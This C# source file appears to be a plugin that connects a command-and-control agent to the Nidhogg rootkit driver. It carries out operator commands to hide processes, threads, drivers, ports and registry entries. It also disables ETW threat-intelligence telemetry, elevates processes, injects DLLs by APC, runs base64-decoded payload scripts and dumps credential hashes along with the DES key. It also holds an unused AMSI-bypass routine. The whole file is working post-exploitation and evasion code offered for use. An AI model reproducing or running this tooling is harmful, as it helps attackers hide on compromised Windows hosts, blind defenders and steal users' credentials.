using Agent.Interfaces;
using Agent.Models;
using Agent.Utilities;
using System.Text.Json;
using nidhogg;
using NidhoggCSharpApi;
using System.Runtime.InteropServices;
using System.Text;
using static NidhoggCSharpApi.NidhoggApi;

namespace Agent
{
    public class Plugin : IPlugin
    {
        public string Name => "nidhogg";
        private IMessageManager messageManager { get; set; }
        public Plugin(IMessageManager messageManager, IAgentConfig config, ILogger logger, ITokenManager tokenManager, ISpawner spawner, IPythonManager pythonManager)
        {
            this.messageManager = messageManager;
        }
        public async Task Execute(ServerJob job)
        {
            NidhoggArgs? args;
            try
            {
                args = JsonSerializer.Deserialize<NidhoggArgs>(job.task.parameters);
            }
            catch (Exception e)
            {
                this.messageManager.WriteLine($"Failed to parse arguments: {e.Message}", job.task.id, true, "error");
                return;
            }

            if (args is null || string.IsNullOrWhiteSpace(args.command))
            {
                this.messageManager.WriteLine("Invalid or missing Nidhogg arguments.", job.task.id, true, "error");
                return;
            }

            try
            {
                using var nidhogg = new NidhoggApi();
                if (!nidhogg.IsConnected)
                {
                    this.messageManager.WriteLine(nidhogg.LastErrorMessage, job.task.id, true, "error");
                    return;
                }

                await this.HandleNidhoggCommand(nidhogg, args, job.task.id);
            }
            catch (Exception e)
            {
                this.messageManager.WriteLine(e.Message, job.task.id, true, "error");
            }
        }

        private async Task HandleNidhoggCommand(NidhoggApi api, NidhoggArgs args, string task_id)
        {
            switch (args.command.ToLower())
            {
                case "executescript":
                    await this.ExecuteNidhoggScript(api, args, task_id);
                    break;
                case "protectfile":
                    await this.ModifyFileProtections(api, args, task_id, true);
                    break;
                case "unprotectfile":
                    await this.ModifyFileProtections(api, args, task_id, false);
                    break;
                case "protectprocess":
                    await this.ModifyProcessProtections(api, args, task_id, true);
                    break;
                case "unprotectprocess":
                    await this.ModifyProcessProtections(api, args, task_id, false);
                    break;
                case "hideprocess":
                    await this.ModifyProcessVisibility(api, args, task_id, true);
                    break;
                case "unhideprocess":
                    await this.ModifyProcessVisibility(api, args, task_id, false);
                    break;
                case "elevateprocess":
                    await this.ModifyProcessElevation(api, args, task_id);
                    break;
                case "hidethread":
                    await this.ModifyThreadVisibility(api, args, task_id, true);
                    break;
                case "unhidethread":
                    await this.ModifyThreadVisibility(api, args, task_id, false);
                    break;
                case "protectthread":
                    await this.ModifyThreadProtection(api, args, task_id, true);
                    break;
                case "unprotectthread":
                    await this.ModifyThreadProtection(api, args, task_id, false);
                    break;
                case "protectregistrykey":
                    await this.ModifyRegistryKeyProtection(api, args, task_id, true);
                    break;
                case "unprotectregistrykey":
                    await this.ModifyRegistryKeyProtection(api, args, task_id, false);
                    break;
                case "hideregistrykey":
                    await this.ModifyRegistryKeyVisibility(api, args, task_id, true);
                    break;
                case "unhideregistrykey":
                    await this.ModifyRegistryKeyVisibility(api, args, task_id, false);
                    break;
                case "protectregistryvalue":
                    await this.ModifyRegistryValueProtection(api, args, task_id, true);
                    break;
                case "unprotectregistryvalue":
                    await this.ModifyRegistryValueProtection(api, args, task_id, false);
                    break;
                case "hideregistryvalue":
                    await this.ModifyRegistryValueVisibility(api, args, task_id, true);
                    break;
                case "unhideregistryvalue":
                    await this.ModifyRegistryValueVisibility(api, args, task_id, false);
                    break;
                case "enableetwti":
                    await this.NidhoggModifyEtwTi(api, task_id, true);
                    break;
                case "disableetwti":
                    await this.NidhoggModifyEtwTi(api, task_id, false);
                    break;
                case "hidedriver":
                    await this.NidhoggModifyDriverVisibility(api, args, task_id, true);
                    break;
                case "unhidedriver":
                    await this.NidhoggModifyDriverVisibility(api, args, task_id, false);
                    break;
                case "hidemodule":
                    await this.NidhoggModifyModuleVisibility(api, args, task_id);
                    break;
                case "hideport":
                    await this.NidhoggModifyPortVisibility(api, args, task_id, true);
                    break;
                case "unhideport":
                    await this.NidhoggModifyPortVisibility(api, args, task_id, false);
                    break;
                case "dumpcreds":
                    await this.NidhoggDumpCredentials(api, task_id);
                    break;
                case "injectdll":
                    await this.NidhoggDllInjection(api, args, task_id);
                    break;
                default:
                    this.messageManager.WriteLine($"Unknown command: {args.command}", task_id, true, "error");
                    break;
            }
        }

        private async Task ExecuteNidhoggScript(NidhoggApi api, NidhoggArgs args, string task_id)
        {
            if (string.IsNullOrWhiteSpace(args.script))
            {
                this.messageManager.WriteLine("Missing script payload.", task_id, true, "error");
                return;
            }

            byte[] fileData;
            try
            {
                fileData = Misc.Base64DecodeToByteArray(args.script);
            }
            catch (Exception e)
            {
                this.messageManager.WriteLine($"Failed to decode script: {e.Message}", task_id, true, "error");
                return;
            }

            if (fileData.Length == 0)
            {
                this.messageManager.WriteLine("Script payload is empty.", task_id, true, "error");
                return;
            }

            IntPtr dataPtr = Marshal.AllocHGlobal(fileData.Length);
            NidhoggApi.NidhoggErrorCodes error;
            try
            {
                Marshal.Copy(fileData, 0, dataPtr, fileData.Length);
                error = api.ExecuteScript(dataPtr, (uint)fileData.Length);
            }
            finally
            {
                if (dataPtr != IntPtr.Zero)
                {
                    Marshal.FreeHGlobal(dataPtr);
                }
            }

            if (error != NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS)
            {
                this.messageManager.WriteLine($"Failed to execute script: {error}", task_id, true, "error");
                return;
            }

            this.messageManager.WriteLine("Script executed succesfully", task_id, true);
        }
        private async Task ModifyFileProtections(NidhoggApi api, NidhoggArgs args, string task_id, bool protect)
        {
            StringBuilder sb = new StringBuilder();
            NidhoggApi.NidhoggErrorCodes err;

            if (protect)
            {
                err = api.FileProtect(args.path);

                if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
                {
                    this.messageManager.WriteLine($"Failed to protect file: {err}", task_id, true, "error");
                    return;
                }
                sb.AppendLine("[+] File protected successfully.");
            }
            else
            {
                err = api.FileUnprotect(args.path);

                if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
                {
                    this.messageManager.WriteLine($"Failed to unprotect file: {err}", task_id, true, "error");
                    return;
                }
                sb.AppendLine("[+] File unprotected successfully.");
            }

            sb.AppendLine("[+] Files after protect:");

            string[] files = api.QueryFiles() ?? new string[0];

            foreach (var file in files)
            {
                sb.AppendLine($"\t{file}");
            }

            this.messageManager.WriteLine(sb.ToString(), task_id, true);
        }
        private async Task ModifyProcessProtections(NidhoggApi api, NidhoggArgs args, string task_id, bool protect)
        {
            StringBuilder sb = new StringBuilder();
            NidhoggApi.NidhoggErrorCodes err;

            if (protect)
            {
                err = api.ProcessProtect(args.id);

                if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
                {
                    this.messageManager.WriteLine($"Failed to protect process: {err}", task_id, true, "error");
                    return;
                }
                sb.AppendLine("[+] Process protected successfully.");

            }
            else
            {
                err = api.ProcessUnprotect(args.id);

                if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
                {
                    this.messageManager.WriteLine($"Failed to unprotect process: {err}", task_id, true, "error");
                    return;
                }
                sb.AppendLine("[+] Process unprotected successfully.");
            }

            sb.AppendLine("[+] Protected Processes:");

            uint[] procs = api.QueryProtectedProcesses() ?? new uint[0];

            foreach (var proc in procs)
            {
                sb.AppendLine($"\t{proc}");
            }

            this.messageManager.WriteLine(sb.ToString(), task_id, true);
        }
        private async Task ModifyProcessVisibility(NidhoggApi api, NidhoggArgs args, string task_id, bool hide)
        {
            StringBuilder sb = new StringBuilder();
            NidhoggApi.NidhoggErrorCodes err;
            if (hide)
            {
                err = api.ProcessHide(args.id);

                if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
                {
                    this.messageManager.WriteLine($"Failed to hide process: {err}", task_id, true, "error");
                    return;
                }
                sb.AppendLine("[+] Process hidden successfully.");

            }
            else
            {
                err = api.ProcessUnhide(args.id);

                if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
                {
                    this.messageManager.WriteLine($"Failed to unhide process: {err}", task_id, true, "error");
                    return;
                }
                sb.AppendLine("[+] Process unhidden successfully.");
            }

            sb.AppendLine("Successfully modified visibility of process: " + args.id);


            this.messageManager.WriteLine(sb.ToString(), task_id, true);
        }
        private async Task ModifyProcessElevation(NidhoggApi api, NidhoggArgs args, string task_id)
        {
            StringBuilder sb = new StringBuilder();
            NidhoggApi.NidhoggErrorCodes err;
            err = api.ProcessElevate(args.id);

            if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
            {
                this.messageManager.WriteLine($"Failed to protect process: {err}", task_id, true, "error");
                return;
            }

            sb.AppendLine("Successfully elevated process: " + args.id);
            this.messageManager.WriteLine(sb.ToString(), task_id, true);
        }
        private async Task ModifyThreadVisibility(NidhoggApi api, NidhoggArgs args, string task_id, bool hide)
        {
            StringBuilder sb = new StringBuilder();
            NidhoggApi.NidhoggErrorCodes err;
            if (hide)
            {
                err = api.ThreadHide(args.id);

                if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
                {
                    this.messageManager.WriteLine($"Failed to hide thread: {err}", task_id, true, "error");
                    return;
                }
                sb.AppendLine("[+] Succesfully hid thread: " + args.id);
            }
            else
            {
                err = api.ThreadUnhide(args.id);

                if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
                {
                    this.messageManager.WriteLine($"Failed to unhide thread: {err}", task_id, true, "error");
                    return;
                }
                sb.AppendLine("[+] Succesfully unhid thread: " + args.id);
            }
            this.messageManager.WriteLine(sb.ToString(), task_id, true); ;
        }
        private async Task ModifyThreadProtection(NidhoggApi api, NidhoggArgs args, string task_id, bool protect)
        {
            StringBuilder sb = new StringBuilder();
            NidhoggApi.NidhoggErrorCodes err;
            if (protect)
            {
                err = api.ThreadProtect(args.id);

                if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
                {
                    this.messageManager.WriteLine($"Failed to protect thread: {err}", task_id, true, "error");
                    return;
                }
                sb.AppendLine("[+] Succesfully protected thread: " + args.id);
            }
            else
            {
                err = api.ThreadUnprotect(args.id);

                if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
                {
                    this.messageManager.WriteLine($"Failed to unprotect thread: {err}", task_id, true, "error");
                    return;
                }
                sb.AppendLine("[+] Succesfully unprotected thread: " + args.id);
            }

            sb.AppendLine("[+] Protected Threads");

            uint[] tids = api.QueryProtectedThreads() ?? new uint[0];

            foreach (var tid in tids)
            {
                sb.AppendLine("\t" +  tid);
            }


            this.messageManager.WriteLine(sb.ToString(), task_id, true);
        }
        private async Task ModifyRegistryKeyProtection(NidhoggApi api, NidhoggArgs args, string task_id, bool protect)
        {
            StringBuilder sb = new StringBuilder();
            NidhoggApi.NidhoggErrorCodes err;
            if (protect)
            {
                err = api.RegistryProtectKey(args.path);

                if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
                {
                    this.messageManager.WriteLine($"Failed to protect key: {err}", task_id, true, "error");
                    return;
                }
                sb.AppendLine("[+] Succesfully protected key: " + args.path);
            }
            else
            {
                err = api.RegistryUnprotectKey(args.path);

                if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
                {
                    this.messageManager.WriteLine($"Failed to unprotect key: {err}", task_id, true, "error");
                    return;
                }
                sb.AppendLine("[+] Succesfully unprotected key: " + args.path);
            }

            sb.AppendLine("[+] Protected registry keys");
            foreach (var val in api.QueryProtectedRegistryKeys() ?? new string[0])
            {
                sb.AppendLine("\t" + val);
            }
            this.messageManager.WriteLine(sb.ToString(), task_id, true);
        }
        private async Task ModifyRegistryKeyVisibility(NidhoggApi api, NidhoggArgs args, string task_id, bool hide)
        {
            StringBuilder sb = new StringBuilder();
            NidhoggApi.NidhoggErrorCodes err;
            if (hide)
            {
                err = api.RegistryHideKey(args.path);

                if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
                {
                    this.messageManager.WriteLine($"Failed to hide key: {err}", task_id, true, "error");
                    return;
                }
                sb.AppendLine("[+] Succesfully hid Key: " + args.path);
            }
            else
            {
                err = api.RegistryUnhideKey(args.path);

                if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
                {
                    this.messageManager.WriteLine($"Failed to hide key: {err}", task_id, true, "error");
                    return;
                }
                sb.AppendLine("[+] Succesfully unhid Key: " + args.path);
            }

            sb.AppendLine("[+] Hidden registry keys");

            foreach (var val in api.QueryHiddenRegistryKeys() ?? new string[0])
            {
                sb.AppendLine("\t" + val);
            }
            this.messageManager.WriteLine(sb.ToString(), task_id, true);
        }
        private async Task ModifyRegistryValueProtection(NidhoggApi api, NidhoggArgs args, string task_id, bool protect)
        {
            StringBuilder sb = new StringBuilder();
            NidhoggApi.NidhoggErrorCodes err;
            if (protect)
            {
                err = api.RegistryProtectValue(args.path, args.value);

                if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
                {
                    this.messageManager.WriteLine($"Failed to protect value: {err}", task_id, true, "error");
                    return;
                }
                sb.AppendLine("[+] Succesfully protected value: " + args.value + " at: " + args.path);
            }
            else
            {
                err = api.RegistryUnprotectValue(args.path, args.value);

                if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
                {
                    this.messageManager.WriteLine($"Failed to unprotect value: {err}", task_id, true, "error");
                    return;
                }
                sb.AppendLine("[+] Succesfully unprotected value: " + args.value + " at: " + args.path);
            }

            sb.AppendLine("[+] Protected registry values");

            foreach (var val in api.QueryProtectedRegistryValues() ?? new Dictionary<string, string>())
            {
                sb.AppendLine("\t" + val);
            }
            this.messageManager.WriteLine(sb.ToString(), task_id, true);
        }
        private async Task ModifyRegistryValueVisibility(NidhoggApi api, NidhoggArgs args, string task_id, bool hide)
        {
            StringBuilder sb = new StringBuilder();
            NidhoggApi.NidhoggErrorCodes err;
            if (hide)
            {
                err = api.RegistryHideValue(args.path, args.value);

                if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
                {
                    this.messageManager.WriteLine($"Failed to hide value: {err}", task_id, true, "error");
                    return;
                }
                sb.AppendLine("[+] Succesfully hid value: " + args.value + " at: " + args.path);
            }
            else
            {
                err = api.RegistryUnhideValue(args.path, args.value);

                if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
                {
                    this.messageManager.WriteLine($"Failed to unhide value: {err}", task_id, true, "error");
                    return;
                }
                sb.AppendLine("[+] Succesfully unhid value: " + args.value + " at: " + args.path);
            }

            sb.AppendLine("[+] Hidden registry values");

            foreach (var val in api.QueryHiddenRegistryValues() ?? new Dictionary<string, string>())
            {
                sb.AppendLine("\t" + val);
            }
            this.messageManager.WriteLine(sb.ToString(), task_id, true);
        }
        private async Task NidhoggModifyEtwTi(NidhoggApi api, string task_id, bool enable)
        {
            StringBuilder sb = new StringBuilder();
            NidhoggApi.NidhoggErrorCodes err = api.EnableDisableEtwTi(enable);

            if (err != NidhoggErrorCodes.NIDHOGG_SUCCESS)
            {
                this.messageManager.WriteLine($"Failed to disable etwti: {err}", task_id, true, "error");
                return;
            }

            sb.AppendLine(enable ? "[+] Etwti enabled" : "[+] Etwti disabled");

            this.messageManager.WriteLine(sb.ToString(), task_id, true);
        }
        private async Task NidhoggModifyDriverVisibility(NidhoggApi api, NidhoggArgs args, string task_id, bool hide)
        {
            StringBuilder sb = new StringBuilder();
            NidhoggApi.NidhoggErrorCodes err;
            if (hide)
            {
                err = api.HideDriver(args.path);

                if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
                {
                    this.messageManager.WriteLine($"Failed to hide driver: {err}", task_id, true, "error");
                    return;
                }

                sb.AppendLine("[+] Succesfully hid driver: " + args.path);
            }
            else
            {
                err = api.UnhideDriver(args.path);

                if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
                {
                    this.messageManager.WriteLine($"Failed to unhide unhide: {err}", task_id, true, "error");
                    return;
                }

                sb.AppendLine("[+] Succesfully unhid driver: " + args.path);
            }
 
            this.messageManager.WriteLine(sb.ToString(), task_id, true);
        }
        private async Task NidhoggModifyAmsi(NidhoggApi api, NidhoggArgs args, string task_id)
        {
            StringBuilder sb = new StringBuilder();
            NidhoggApi.NidhoggErrorCodes err;

            err = api.AmsiBypass(args.id);
            if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
            {
                this.messageManager.WriteLine($"Failed to patch: {err}", task_id, true, "error");
                return;
            }

            sb.AppendLine("Success");
            this.messageManager.WriteLine(sb.ToString(), task_id, true);
        }
        private async Task NidhoggModifyModuleVisibility(NidhoggApi api, NidhoggArgs args, string task_id)
        {
            StringBuilder sb = new StringBuilder();
            NidhoggApi.NidhoggErrorCodes err;
            err = api.HideModule(args.id, args.path);

            if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
            {
                this.messageManager.WriteLine($"Failed to modify module: {err}", task_id, true, "error");
                return;
            }

            sb.AppendLine("Succesfully modified module");
            this.messageManager.WriteLine(sb.ToString(), task_id, true);
        }
        private async Task NidhoggModifyPortVisibility(NidhoggApi api, NidhoggArgs args, string task_id, bool hide)
        {
            StringBuilder sb = new StringBuilder();
            NidhoggApi.NidhoggErrorCodes err;
            if (hide)
            {
                err = api.HidePort((ushort)args.id, false, PortType.TCP);

                if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
                {
                    this.messageManager.WriteLine($"Failed to hide driver: {err}", task_id, true, "error");
                    return;
                }
                sb.AppendLine("[+] Succesfully hid port: " + args.id);
            }
            else
            {
                err = api.UnhidePort((ushort)args.id, false, PortType.TCP);

                if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
                {
                    this.messageManager.WriteLine($"Failed to unhide unhide: {err}", task_id, true, "error");
                    return;
                }
                sb.AppendLine("[+] Succesfully unhid port: " + args.id);
            }

            sb.AppendLine("[+] Hidden Ports: ");
            foreach (var port in api.QueryHiddenPorts() ?? new HiddenPort[0])
            {
                
                sb.AppendLine($"\tPort: {port.Port}\t Remote:{port.Remote}\t Tcp: {port.Type}");
            }

            this.messageManager.WriteLine(sb.ToString(), task_id, true);
        }
        private async Task NidhoggDumpCredentials(NidhoggApi api, string task_id)
        {
            StringBuilder sb = new StringBuilder();
            Credentials[] credentials;
            DesKeyInformation desKey;
            string currentUsername;
            string currentDomain;
            string currentEncryptedHash;

            (credentials, desKey) = api.DumpCredentials();
            if (credentials == null)
            {
                string detail = string.IsNullOrEmpty(api.LastErrorMessage) ? "Failed to dump credentials." : api.LastErrorMessage;
                this.messageManager.WriteLine($"[-] {detail}", task_id, true, "error");
                return;
            }

            try
            {
                sb.AppendLine("[+] Des Key:");
                byte[] dataBytes = new byte[desKey.Size];
                if (desKey.Data != IntPtr.Zero && desKey.Size > 0)
                {
                    Marshal.Copy(desKey.Data, dataBytes, 0, (int)desKey.Size);
                }

                foreach (byte b in dataBytes)
                {
                    sb.Append(b.ToString("X2"));
                    sb.Append(" ");
                }
                sb.AppendLine();
                sb.AppendLine("[+] Credentials:");
                foreach (Credentials credential in credentials)
                {
                    currentUsername = Marshal.PtrToStringUni(credential.Username.Buffer) ?? string.Empty;
                    sb.AppendLine($"Username: {currentUsername}");
                    currentDomain = Marshal.PtrToStringUni(credential.Domain.Buffer) ?? string.Empty;
                    sb.AppendLine($"Domain: {currentDomain}");
                    currentEncryptedHash = Marshal.PtrToStringUni(credential.EncryptedHash.Buffer) ?? string.Empty;

                    // Print encrypted hash as hex
                    byte[] hashBytes = Encoding.Unicode.GetBytes(currentEncryptedHash);
                    string hexString = BitConverter.ToString(hashBytes).Replace("-", " ");
                    sb.AppendLine($"Encrypted hash: {hexString}");
                }
                this.messageManager.WriteLine(sb.ToString(), task_id, true);
            }
            finally
            {
                if (desKey.Data != IntPtr.Zero)
                {
                    Marshal.FreeHGlobal(desKey.Data);
                }

                foreach (Credentials credential in credentials)
                {
                    if (credential.Username.Buffer != IntPtr.Zero)
                        Marshal.FreeHGlobal(credential.Username.Buffer);
                    if (credential.Domain.Buffer != IntPtr.Zero)
                        Marshal.FreeHGlobal(credential.Domain.Buffer);
                    if (credential.EncryptedHash.Buffer != IntPtr.Zero)
                        Marshal.FreeHGlobal(credential.EncryptedHash.Buffer);
                }
            }
        }
        //Add support for specifying the type
        private async Task NidhoggDllInjection(NidhoggApi api, NidhoggArgs args, string task_id)
        {
            StringBuilder sb = new StringBuilder();

            var err = api.DllInject(args.id, args.path, InjectionType.APCInjection);
            if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
            {
                this.messageManager.WriteLine($"Failed to inject dll: {err}", task_id, true, "error");
                return;
            }

            sb.AppendLine($"Succesfully injected {args.path} into {args.id}.");
            this.messageManager.WriteLine(sb.ToString(), task_id, true);
        }
    }
}
